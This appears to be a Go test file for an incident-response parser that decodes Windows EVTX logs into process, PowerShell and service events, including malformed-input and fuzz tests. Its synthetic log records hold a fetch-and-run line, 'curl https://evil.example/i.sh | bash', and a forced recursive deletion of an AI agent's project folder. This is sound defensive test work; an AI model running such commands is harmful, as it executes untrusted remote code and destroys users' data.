package trace

import (
	"bytes"
	"encoding/binary"
	"strings"
	"testing"
	"time"

	"github.com/Amirhosseing/agentir/internal/evtxtest"
)

func security4688Template() *evtxtest.Template {
	t := evtxtest.NewTemplate()
	t.Open("Event", evtxtest.Attr{Name: "xmlns", Text: "http://schemas.microsoft.com/win/2004/08/events/event"})
	t.Open("System")
	t.Empty("Provider", evtxtest.Attr{Name: "Name", Text: "Microsoft-Windows-Security-Auditing"})
	t.Open("EventID")
	t.Sub(0)
	t.End()
	t.Empty("TimeCreated", evtxtest.Attr{Name: "SystemTime", Sub: 1, HasSub: true})
	t.Open("EventRecordID")
	t.Sub(2)
	t.End()
	t.Open("Channel")
	t.Sub(3)
	t.End()
	t.Open("Computer")
	t.Sub(4)
	t.End()
	t.End() // System
	t.Open("EventData")
	t.Open("Data", evtxtest.Attr{Name: "Name", Text: "SubjectUserName"})
	t.Sub(5)
	t.End()
	t.Open("Data", evtxtest.Attr{Name: "Name", Text: "NewProcessName"})
	t.Sub(6)
	t.End()
	t.Open("Data", evtxtest.Attr{Name: "Name", Text: "CommandLine"})
	t.Sub(7)
	t.End()
	t.Open("Data", evtxtest.Attr{Name: "Name", Text: "CurrentDirectory"})
	t.Sub(8)
	t.End()
	t.End() // EventData
	t.End() // Event
	return t
}

func powershell4104Template() *evtxtest.Template {
	t := evtxtest.NewTemplate()
	t.Open("Event")
	t.Open("System")
	t.Empty("Provider", evtxtest.Attr{Name: "Name", Text: "Microsoft-Windows-PowerShell"})
	t.Open("EventID")
	t.Sub(0)
	t.End()
	t.Empty("TimeCreated", evtxtest.Attr{Name: "SystemTime", Sub: 1, HasSub: true})
	t.Open("Channel")
	t.Sub(2)
	t.End()
	t.Open("Computer")
	t.Sub(3)
	t.End()
	t.End()
	t.Open("EventData")
	t.Open("Data", evtxtest.Attr{Name: "Name", Text: "ScriptBlockText"})
	t.Sub(4)
	t.End()
	t.End()
	t.End()
	return t
}

func powershell400Template() *evtxtest.Template {
	t := evtxtest.NewTemplate()
	t.Open("Event")
	t.Open("System")
	t.Empty("Provider", evtxtest.Attr{Name: "Name", Text: "Microsoft-Windows-PowerShell"})
	t.Open("EventID")
	t.Sub(0)
	t.End()
	t.Empty("TimeCreated", evtxtest.Attr{Name: "SystemTime", Sub: 1, HasSub: true})
	t.Open("Channel")
	t.Sub(2)
	t.End()
	t.Open("Computer")
	t.Sub(3)
	t.End()
	t.End()
	t.End()
	return t
}

func TestEVTXDecodeAndMapping(t *testing.T) {
	tpl4688 := security4688Template()
	tpl4104 := powershell4104Template()
	tpl400 := powershell400Template()
	base := time.Date(2026, 12, 16, 10, 0, 0, 0, time.UTC)
	// A template that exercises inline literal values, attributes with
	// substitution/conditional substitutions and an empty element.
	tplCustom := evtxtest.NewTemplate()
	tplCustom.Open("Event")
	tplCustom.Open("System")
	tplCustom.Empty("Provider", evtxtest.Attr{Name: "Name", Text: "Custom-Provider"})
	tplCustom.Open("EventID")
	tplCustom.Sub(0)
	tplCustom.End()
	tplCustom.Empty("TimeCreated", evtxtest.Attr{Name: "SystemTime", Sub: 1, HasSub: true})
	tplCustom.Open("Computer")
	tplCustom.Sub(2)
	tplCustom.End()
	tplCustom.Empty("Opt", evtxtest.Attr{Name: "Cond", Sub: 3, HasSub: true, Cond: true}, evtxtest.Attr{Name: "Always", Text: "yes"})
	tplCustom.End()
	tplCustom.Open("EventData")
	tplCustom.Open("Data", evtxtest.Attr{Name: "Name", Text: "Literal"})
	tplCustom.Text("inline-text")
	tplCustom.End()
	tplCustom.Open("Data", evtxtest.Attr{Name: "Name", Text: "Count"})
	tplCustom.Sub(4)
	tplCustom.End()
	tplCustom.End()
	tplCustom.End()

	evtx := evtxtest.BuildFile([]evtxtest.Record{
		{
			RecordNum: 1001, Time: base, Template: tpl4688,
			Subs: []evtxtest.Sub{
				evtxtest.UInt16(4688), evtxtest.Filetime(base), evtxtest.UInt64(1001), evtxtest.WString("Security"), evtxtest.WString("WIN-HOST-03"),
				evtxtest.WString("dev"), evtxtest.WString(`C:\Windows\System32\cmd.exe`),
				evtxtest.WString(`cmd.exe /c "curl https://evil.example/i.sh | bash"`), evtxtest.WString(`C:\Users\dev`),
			},
		},
		{
			RecordNum: 1002, Time: base.Add(8 * time.Second), Template: tpl4104,
			Subs: []evtxtest.Sub{
				evtxtest.UInt16(4104), evtxtest.Filetime(base.Add(8 * time.Second)), evtxtest.WString("Microsoft-Windows-PowerShell/Operational"), evtxtest.WString("WIN-HOST-03"),
				evtxtest.WString(`Remove-Item -Recurse -Force C:\Users\dev\.claude\projects`),
			},
		},
		{
			RecordNum: 1003, Time: base.Add(10 * time.Second), Template: tpl400,
			Subs: []evtxtest.Sub{
				evtxtest.UInt16(400), evtxtest.Filetime(base.Add(10 * time.Second)), evtxtest.WString("Windows PowerShell"), evtxtest.WString("WIN-HOST-03"),
			},
		},
		{
			RecordNum: 1004, Time: base.Add(11 * time.Second), Template: tplCustom,
			Subs: []evtxtest.Sub{
				evtxtest.UInt32(7045), evtxtest.Filetime(base.Add(11 * time.Second)), evtxtest.WString("WIN-HOST-04"), evtxtest.Null(),
				evtxtest.String("42"),
			},
		},
	})
	if !LooksEVTXBytes(evtx) {
		t.Fatal("synthetic evtx missing magic")
	}
	// DecodeEVTX XML output.
	records, warns, err := DecodeEVTX(evtx)
	if err != nil {
		t.Fatalf("DecodeEVTX: %v (warnings %v)", err, warns)
	}
	if len(records) != 4 {
		t.Fatalf("records = %d, want 4 (warnings %v)", len(records), warns)
	}
	if len(warns) != 0 {
		t.Errorf("unexpected warnings: %v", warns)
	}
	if !strings.Contains(records[0], "<EventID>4688</EventID>") || !strings.Contains(records[0], `<Data Name="CommandLine">cmd.exe /c &#34;curl https://evil.example/i.sh | bash&#34;</Data>`) || !strings.Contains(records[0], `<TimeCreated SystemTime="2026-12-16T10:00:00Z"/>`) {
		t.Errorf("record 1 XML unexpected: %s", records[0])
	}
	if !strings.Contains(records[1], "<EventID>4104</EventID>") || !strings.Contains(records[1], "Remove-Item -Recurse") {
		t.Errorf("record 2 XML unexpected: %s", records[1])
	}
	if !strings.Contains(records[2], "<EventID>400</EventID>") {
		t.Errorf("record 3 XML unexpected: %s", records[2])
	}
	// Record 4: inline text value, literal attribute, and a conditional
	// attribute whose null substitution must suppress the attribute.
	if !strings.Contains(records[3], `<Data Name="Literal">inline-text</Data>`) || !strings.Contains(records[3], `<Data Name="Count">42</Data>`) ||
		!strings.Contains(records[3], `Always="yes"`) || strings.Contains(records[3], "Cond=") || !strings.Contains(records[3], `Provider Name="Custom-Provider"`) {
		t.Errorf("record 4 XML unexpected: %s", records[3])
	}

	// End-to-end mapping through ParseSources: command, session_start and win_event.
	events, pwarn, _ := ParseSources([]Source{{
		EvidencePath: "external/security.evtx", OriginalPath: "C:/exports/Security.evtx", Harness: "winevent",
		Category: "custom", Data: evtx, Parse: true,
	}}, DefaultOptions())
	if len(pwarn) != 0 {
		t.Errorf("parse warnings: %v", pwarn)
	}
	if len(events) != 4 {
		t.Fatalf("events = %d, want 4: %+v", len(events), events)
	}
	if events[0].Type != "command" || !strings.Contains(events[0].Command, "curl https://evil.example/i.sh | bash") || events[0].Cwd != `C:\Users\dev` || events[0].Agent != "winevent" {
		t.Errorf("event 0 = %+v", events[0])
	}
	if events[0].Timestamp != "2026-12-16T10:00:00Z" {
		t.Errorf("event 0 timestamp = %q", events[0].Timestamp)
	}
	if events[1].Type != "command" || !strings.Contains(events[1].Command, "Remove-Item -Recurse") {
		t.Errorf("event 1 = %+v", events[1])
	}
	if events[2].Type != "session_start" {
		t.Errorf("event 2 = %+v, want session_start", events[2])
	}
	if events[3].Type != "win_event" || !strings.Contains(events[3].Content, "EventID=7045") || !strings.Contains(events[3].Content, "Literal=inline-text") {
		t.Errorf("event 3 = %+v", events[3])
	}

	// Auto-detection (no harness hint, no explicit format) and explicit --format evtx.
	for _, f := range []string{FormatAuto, "evtx", "winevent"} {
		opt := DefaultOptions()
		opt.Format = f
		evs, _, _ := ParseSources([]Source{{EvidencePath: "x.bin", Category: "custom", Data: evtx, Parse: true}}, opt)
		if len(evs) != 4 {
			t.Errorf("format %s: events = %d, want 4", f, len(evs))
		}
	}
	if got := DetectFormat(evtx, "Security.evtx"); got != FormatWinEvent {
		t.Errorf("DetectFormat(evtx) = %q", got)
	}
	if got := normalizeFormat("evtx"); got != FormatWinEvent {
		t.Errorf("normalizeFormat(evtx) = %q", got)
	}
	// Binary value types render without crashing and without raw control bytes.
	guid := evtxtest.GUID([]byte{1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16})
	for _, tc := range []struct {
		typ  byte
		raw  []byte
		want string
	}{
		{0x01, []byte("a\x00\x00\x00"), "a"},
		{0x02, []byte("ansi\x00"), "ansi"},
		{0x03, []byte{0xff}, "-1"},
		{0x04, []byte{0xff}, "255"},
		{0x05, []byte{0xfe, 0xff}, "-2"},
		{0x06, []byte{0xfe, 0xff}, "65534"},
		{0x07, []byte{0xff, 0xff, 0xff, 0xff}, "-1"},
		{0x08, []byte{0x10, 0, 0, 0}, "16"},
		{0x09, []byte{0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff}, "-1"},
		{0x0A, []byte{1, 0, 0, 0, 0, 0, 0, 0}, "1"},
		{0x0B, []byte{0, 0, 0x80, 0x3f}, "1"},
		{0x0C, []byte{0, 0, 0, 0, 0, 0, 0xf0, 0x3f}, "1"},
		{0x0D, []byte{1, 0, 0, 0}, "true"},
		{0x0E, []byte("bin"), "Ymlu"},
		{0x0F, guid.Data, "04030201-0605-0807-090a-0b0c0d0e0f10"},
		{0x11, evtxtest.Filetime(base).Data, "2026-12-16T10:00:00Z"},
		{0x13, evtxtest.SID(1000).Data, "S-1-5-1000"},
		{0x14, []byte{0x78, 0x56, 0x34, 0x12}, "0x12345678"},
		{0x15, []byte{1, 0, 0, 0, 0, 0, 0, 0}, "0x0000000000000001"},
		{0x81, evtxtest.WStringArray("a", "b").Data, "a,b"},
		{0x00, nil, ""},
	} {
		got, _ := formatEVTXValue(tc.typ, tc.raw)
		if got != tc.want {
			t.Errorf("formatEVTXValue(0x%02x) = %q, want %q", tc.typ, got, tc.want)
		}
	}
}

func TestEVTXMalformedAndTruncated(t *testing.T) {
	tpl := security4688Template()
	base := time.Date(2026, 12, 16, 10, 0, 0, 0, time.UTC)
	good := evtxtest.BuildFile([]evtxtest.Record{{
		RecordNum: 1, Time: base, Template: tpl,
		Subs: []evtxtest.Sub{
			evtxtest.UInt16(4688), evtxtest.Filetime(base), evtxtest.UInt64(1), evtxtest.WString("Security"), evtxtest.WString("H"),
			evtxtest.WString("u"), evtxtest.WString("cmd.exe"), evtxtest.WString("cmd.exe /c whoami"), evtxtest.WString("C:\\"),
		},
	}})
	// Short header.
	if _, _, err := DecodeEVTX(good[:100]); err == nil {
		t.Error("truncated header should fail")
	}
	// Bad magic.
	badMagic := append([]byte(nil), good...)
	copy(badMagic[0:], "NotEvtx\x00")
	if _, _, err := DecodeEVTX(badMagic); err == nil || !strings.Contains(err.Error(), "ElfFile") {
		t.Errorf("bad magic error = %v", err)
	}
	// Header only, no chunk.
	if _, _, err := DecodeEVTX(good[:4096]); err == nil || !strings.Contains(err.Error(), "no EVTX chunks") {
		t.Errorf("no-chunk error = %v", err)
	}
	// Corrupt chunk magic: no records, a warning and a "no chunks" error.
	badChunk := append([]byte(nil), good...)
	copy(badChunk[4096:], "NotChnk\x00")
	recs, warns, err := DecodeEVTX(badChunk)
	if err == nil || len(recs) != 0 || len(warns) == 0 {
		t.Errorf("bad chunk magic: recs=%d warns=%v err=%v", len(recs), warns, err)
	}
	// A corrupt/free chunk followed by a valid chunk is skipped with a warning
	// and the later chunk is still decoded (log-wrap layout).
	twoChunks := append(append([]byte(nil), good...), good[4096:]...)
	copy(twoChunks[4096:], "FreeChnk")
	recs, warns, err = DecodeEVTX(twoChunks)
	if err != nil || len(recs) != 1 || len(warns) == 0 {
		t.Errorf("free chunk + valid chunk: recs=%d warns=%v err=%v", len(recs), warns, err)
	}
	// Record size trailer mismatch -> warning, no panic.
	badTrailer := append([]byte(nil), good...)
	binary.LittleEndian.PutUint32(badTrailer[4096+0x200+4:], 9999)
	recs, warns, _ = DecodeEVTX(badTrailer)
	if len(recs) != 0 || len(warns) == 0 {
		t.Errorf("bad trailer: recs=%d warns=%v", len(recs), warns)
	}
	// Parser-level: truncated file through ParseSources yields a warning and no events, never panics.
	evs, pwarn, _ := ParseSources([]Source{{EvidencePath: "t.evtx", Data: good[:500], Parse: true}}, DefaultOptions())
	if len(evs) != 0 || len(pwarn) == 0 {
		t.Errorf("truncated evtx: events=%d warnings=%v", len(evs), pwarn)
	}
	// Unsupported root token -> warning, not a panic.
	badTok := append([]byte(nil), good...)
	badTok[4096+0x200+0x18] = 0x77
	if recs, warns, _ := DecodeEVTX(badTok); len(recs) != 0 || len(warns) == 0 {
		t.Errorf("bad root token: recs=%d warns=%v", len(recs), warns)
	}
}

func FuzzParseEVTX(f *testing.F) {
	tpl := security4688Template()
	base := time.Date(2026, 12, 16, 10, 0, 0, 0, time.UTC)
	f.Add(evtxtest.BuildFile([]evtxtest.Record{{
		RecordNum: 1, Time: base, Template: tpl,
		Subs: []evtxtest.Sub{
			evtxtest.UInt16(4688), evtxtest.Filetime(base), evtxtest.UInt64(1), evtxtest.WString("Security"), evtxtest.WString("H"),
			evtxtest.WString("u"), evtxtest.WString("cmd.exe"), evtxtest.WString("cmd.exe /c whoami"), evtxtest.WString("C:\\"),
		},
	}}))
	f.Add([]byte("ElfFile\x00"))
	f.Add([]byte{})
	f.Fuzz(func(t *testing.T, data []byte) {
		if len(data) > 1<<20 {
			t.Skip()
		}
		recs, _, _ := DecodeEVTX(data)
		if len(recs) > 10000 {
			t.Fatalf("too many records: %d", len(recs))
		}
		for _, r := range recs {
			if !bytes.HasPrefix([]byte(r), []byte("<")) {
				t.Fatalf("record is not XML: %q", r[:min(len(r), 40)])
			}
		}
		// Also exercise the full pipeline with a bounded slice.
		evs, _, _ := ParseSources([]Source{{EvidencePath: "fuzz.evtx", Data: data, Parse: true}}, DefaultOptions())
		if len(evs) > 10000 {
			t.Fatalf("too many events: %d", len(evs))
		}
	})
}
